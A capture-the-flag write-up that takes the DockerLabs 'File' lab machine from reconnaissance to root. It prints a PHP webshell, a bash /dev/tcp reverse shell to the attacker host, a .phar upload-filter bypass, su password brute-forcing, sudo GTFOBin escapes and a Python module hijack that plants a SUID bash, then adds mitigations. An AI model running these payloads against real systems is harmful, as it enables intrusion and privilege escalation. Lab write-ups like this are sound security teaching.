# 📁 File — CTF | DockerLabs

> _"The one who built the web didn't want to work much, so they made a weird directory ;D"_

Writeup for the vulnerable machine **File** from [DockerLabs](https://dockerlabs.es/). Full walkthrough from initial reconnaissance to **root** — through an anonymous FTP hash, a `.phar` upload-filter bypass, two password-brute tools (**suForce** and **stegseek**), a chain of `sudo` GTFOBins, and a Python library hijack.

|  |  |
|---|---|
| **Platform** | DockerLabs |
| **Difficulty** | Hard |
| **Techniques** | Anonymous FTP · Hash cracking · `.phar` upload bypass · Webshell/RCE · Reverse shell · `su` brute (suForce) · Steganography (stegseek) · GTFOBins (awk/env) · Python library hijack |
| **Target IP** | `172.17.0.2` |
| **Attacker IP** | `172.17.0.1` |

* * *

## 📑 Table of Contents

1. [Reconnaissance](#-1-reconnaissance)
2. [Web & FTP enumeration](#-2-web--ftp-enumeration)
3. [Exploitation — malicious upload (.phar bypass)](#-3-exploitation--malicious-upload-phar-bypass)
4. [Interactive shell (www-data)](#-4-interactive-shell-www-data)
5. [Privesc: www-data → fernando (suForce)](#-5-privesc-www-data--fernando-suforce)
6. [Privesc: fernando → mario (steganography)](#-6-privesc-fernando--mario-steganography)
7. [Privesc: mario → julen → iker (sudo GTFOBins)](#-7-privesc-mario--julen--iker-sudo-gtfobins)
8. [Privesc: iker → root (Python library hijack)](#-8-privesc-iker--root-python-library-hijack)
9. [Attack chain summary](#-attack-chain-summary)
10. [Mitigations](#-mitigations)
11. [References](#-references)

* * *

## 🔍 1. Reconnaissance

We start with a service scan of the target.

```bash
nmap -sC -sV 172.17.0.2
```

![nmap scan](assets/01-nmap.png)

Two ports are open:

- **21/tcp** — vsFTPd 3.0.5, **anonymous login allowed**, with a file `anon.txt`
- **80/tcp** — Apache 2.4.41 (Ubuntu), just the default page

Two separate threads to pull on. We start with the web and come back to that FTP file.

* * *

## 🌐 2. Web & FTP enumeration

The site is only the Apache default page, but viewing the HTML source (`view-source:http://172.17.0.2/`) reveals a comment at the very bottom:

![hint in page source](assets/02-source-hint.png)

> ⚠ **Important detail:** `<!-- El que hizo la web no quiso trabajar mucho, por eso hizo un directorio raro ;D -->` → *"the one who made the web didn't want to work much, so they made a weird directory ;D"*. That's an explicit nudge to fuzz for hidden directories.

So we fuzz:

```bash
ffuf -u "http://172.17.0.2/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

![ffuf finds uploads](assets/03-ffuf-uploads.png)

An `uploads/` directory (301) shows up — somewhere to drop a shell later.

### The FTP file

In parallel we grab `anon.txt` over anonymous FTP:

```bash
ftp 172.17.0.2        # user: anonymous, empty password
ls -la
get anon.txt
exit
more anon.txt
```

![ftp anon.txt hash](assets/04-ftp-anon-hash.png)

`anon.txt` holds a single hash: `53dd9c6005f3cdfc5a69c5c07388016d`. We identify it:

```bash
hashid anon.txt
```

![hashid](assets/05-hashid.png)

32 hex chars → likely MD5. The first `john` run with `--format=MD2` cracks nothing (`0g` = fail); forcing **raw-md5** cracks it instantly:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt anon.txt
```

![john cracks to justin](assets/06-john-justin.png)

Password: **`justin`**.

> ⚠ **Important detail:** there's no SSH (port 22 is closed) and no login form on the site, so `justin` is a **dead end** — a side-quest, not the way in. The real foothold is the upload directory, so we go deeper on the web.

The `/uploads` directory was empty, so there must be a page that *writes* into it. We fuzz again, this time with extensions:

```bash
ffuf -u "http://172.17.0.2/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -e .php,.txt,.bak
```

![ffuf finds file_upload.php](assets/07-ffuf-fileupload.png)

`file_upload.php` (200) is found.

* * *

## 💥 3. Exploitation — malicious upload (.phar bypass)

The upload page is a simple form:

![file_upload.php](assets/08-upload-page.png)

A plain `.php` upload is rejected by the filter. The trick: **Apache still executes `.phar` files as PHP**, and the filter doesn't block that extension. We write two payloads — a cmd webshell and a reverse shell:

The cmd webshell (`shell.phar`):

```php
<?php system($_GET['cmd']); ?>
```

The reverse shell (`smth.phar`), calling back to our box on port 4242:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/172.17.0.1/4242 0>&1'");?>
```

We write them as `.php`, then rename to `.phar` to slip past the filter:

```bash
mv shell.php shell.phar
mv smth.php  smth.phar
```

![phar payloads](assets/09-phar-shells.png)

> ⚠ **Important detail:** blacklist filters that only check the extension are trivially bypassed by any alternative extension the web server still maps to the PHP handler — `.phar`, `.phtml`, `.php5`, etc. The fix is an allowlist, not a blacklist.

Uploading `shell.phar` goes through:

![upload success](assets/10-upload-success.png)

`El archivo shell.phar ha sido subido con exito` — upload successful. The uploaded file lands in `/uploads` and executes:

```
http://172.17.0.2/uploads/shell.phar?cmd=id
```

![RCE as www-data](assets/11-rce-whoami.png)

`uid=33(www-data)` — RCE confirmed. Browsing `/uploads` now shows both payloads:

![uploads listing](assets/12-uploads-listing.png)

* * *

## 🐚 4. Interactive shell (www-data)

We start a listener and trigger the reverse-shell phar (`smth.phar`):

```bash
nc -lvnp 4242
# then browse http://172.17.0.2/uploads/smth.phar
```

![www-data shell caught](assets/13-www-data-shell.png)

The listener catches a shell as **`www-data`** inside the container (`d64eaf4deb22`). We stabilise the TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, then:
stty raw -echo; fg
# then:
export TERM=xterm
```

* * *

## 👑 5. Privesc: www-data → fernando (suForce)

`/home` has four users (`fernando`, `iker`, `julen`, `mario`), all unreadable, and there's no custom SUID. With no creds and SSH closed, we brute-force the local accounts through `su`. We pull **suForce** and a wordlist onto the box:

```bash
cd /tmp
wget --no-check-certificate -q "https://raw.githubusercontent.com/d4t4s3c/suForce/refs/heads/main/suForce"
chmod +x suForce
wget http://172.17.0.1:8888/rockyou.txt    # served from our box
```

![enumerate users + fetch suForce](assets/14-enum-suforce.png)

> ⚠ **Important detail — suForce:** a bash script (`d4t4s3c/suForce`) that brute-forces a local user's password by repeatedly calling `su` with a wordlist. Perfect when you already have a shell but no credentials and SSH is closed. Usage: `bash suForce -u <user> -w <wordlist>`.

```bash
bash suForce -u fernando -w rockyou.txt
```

![suForce cracks fernando](assets/15-suforce-fernando.png)

Password found: **`chocolate`**. We switch user: `su fernando`.

* * *

## 🖼 6. Privesc: fernando → mario (steganography)

In fernando's home there's an image, `dragon-medieval.jpeg` — an image in a home directory screams steganography. `steghide` isn't installed on the box, so we serve the file back to our machine:

```bash
cd /home/fernando && ls -la
python3 -m http.server 8888
```

![fernando home + dragon jpeg](assets/16-fernando-dragon.png)

On our box we download it (`wget http://172.17.0.2:8888/dragon-medieval.jpeg`) and crack it with **stegseek**:

```bash
stegseek dragon-medieval.jpeg /usr/share/wordlists/rockyou.txt
```

![stegseek cracks the passphrase](assets/17-stegseek-crack.png)

> ⚠ **Important detail — stegseek:** a massively faster steghide cracker (`RickdeJager/stegseek`) — it burns through rockyou in seconds. Install from the GitHub release: `sudo apt install -y ./stegseek_0.6-1.deb`. It finds the passphrase **and** extracts the hidden file in one shot.

Passphrase: **`secret`**, hidden file `pass.txt`. We extract it with steghide to confirm:

```bash
steghide extract -sf dragon-medieval.jpeg     # passphrase: secret
more pass.txt
```

![steghide extract](assets/18-steghide-extract.png)

`pass.txt` holds another hash: `cbfdac6008f9cab4083784cbd1874f76618d2a97` (40 hex → SHA-1). We crack it:

```bash
hashid pass.txt
john --wordlist=/usr/share/wordlists/rockyou.txt pass.txt
```

![crack the extracted hash](assets/19-crack-pass-hash.png)

SHA-1 cracks to **`password123`** — this is **mario's** password.

* * *

## 🔗 7. Privesc: mario → julen → iker (sudo GTFOBins)

Switch to mario and check sudo rights:

```bash
su mario        # password123
sudo -l
```

![mario sudo awk](assets/20-mario-sudo-awk.png)

mario may run `/usr/bin/awk` as **julen** with no password. awk is a [GTFOBin](https://gtfobins.github.io/gtfobins/awk/#sudo):

```bash
sudo -u julen /usr/bin/awk 'BEGIN {system("/bin/sh")}'
whoami   # julen
```

![mario to julen](assets/21-mario-to-julen.png)

Now we're **julen**. His `sudo -l` shows `(iker) NOPASSWD: /usr/bin/env` — [env is also a GTFOBin](https://gtfobins.github.io/gtfobins/env/#sudo):

```bash
sudo -u iker /usr/bin/env /bin/sh
whoami   # iker
```

![julen to iker](assets/22-julen-to-iker.png)

Now we're **iker**.

* * *

## 🏆 8. Privesc: iker → root (Python library hijack)

iker's `sudo -l` is the key:

```
(ALL) NOPASSWD: /usr/bin/python3 /home/iker/geo_ip.py
```

`geo_ip.py` starts with `import requests`. Because sudo runs the script **from iker's home directory**, Python searches the current directory for modules *first* — so we drop a malicious `requests.py` right next to it. When the root-run script does `import requests`, **our** code runs as root and makes a SUID copy of bash:

```bash
cd /home/iker
cat > requests.py << 'EOF'
import os
os.system("cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash")
EOF
sudo /usr/bin/python3 /home/iker/geo_ip.py
```

![requests.py library hijack](assets/23-requests-hijack.png)

> ⚠ **Important detail:** Python's import resolution checks the script's own directory before site-packages. If a privileged script `import`s a module and you can write to that directory, you can shadow the module and run code with the script's privileges. The script then errors (`module 'requests' has no attribute 'get'`) — but by then our `import` already ran and `/tmp/rootbash` exists as a root-owned SUID binary.

We launch the SUID bash with `-p` to keep the elevated privileges:

```bash
/tmp/rootbash -p
whoami   # root
cd /root && cat root.txt
```

![root + flag](assets/24-root-flag.png)

🎉 **We are root!**

```
f0ea495293070da50a1c6e483a0525e7
```

As a finishing touch, the root flag is itself an MD5 hash:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=raw-md5 root_flag.txt
john --show --format=raw-md5 root_flag.txt
```

![root flag cracked](assets/25-root-flag-cracked.png)

`f0ea495293070da50a1c6e483a0525e7` → **`pwned!`**

* * *

## 🧩 Attack chain summary

```
anon FTP + web source hint
        │
        ▼
ffuf ──► file_upload.php ──► .php→.phar bypass ──► RCE (www-data)
        │
        ▼
suForce ──► fernando (chocolate)
        │
        ▼
stegseek on dragon-medieval.jpeg ──► SHA-1 ──► mario (password123)
        │
        ▼
sudo awk ──► julen ──► sudo env ──► iker
        │
        ▼
python3 requests.py library hijack ──► 🏁 ROOT
```

* * *

## 🛡 Mitigations

| Flaw | Recommendation |
|---|---|
| Anonymous FTP exposing a credential file | Disable anonymous FTP; never store hashes/secrets on public shares |
| Secret hint left in page source | Don't rely on "hidden" comments/paths for security (security through obscurity) |
| Extension **blacklist** on upload | Use an allowlist of safe extensions; store uploads outside the web root and disable script execution there |
| Weak, reused passwords (`chocolate`, `password123`) | Enforce strong unique passwords; they fall instantly to wordlists |
| Secrets hidden in images | Steganography is not encryption; don't hide credentials in files that ship with the box |
| Dangerous `sudo` rules (`awk`, `env`) | Remove interpreter/shell GTFOBins from sudoers; grant least privilege |
| Root script `import`ing from a writable dir | Pin module paths / run privileged scripts from a trusted, non-writable location |

* * *

## 📚 References

- [GTFOBins — awk (sudo)](https://gtfobins.github.io/gtfobins/awk/#sudo)
- [GTFOBins — env (sudo)](https://gtfobins.github.io/gtfobins/env/#sudo)
- [suForce — d4t4s3c](https://github.com/d4t4s3c/suForce)
- [stegseek — RickdeJager](https://github.com/RickdeJager/stegseek)
- [PayloadsAllTheThings — Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [DockerLabs](https://dockerlabs.es/)
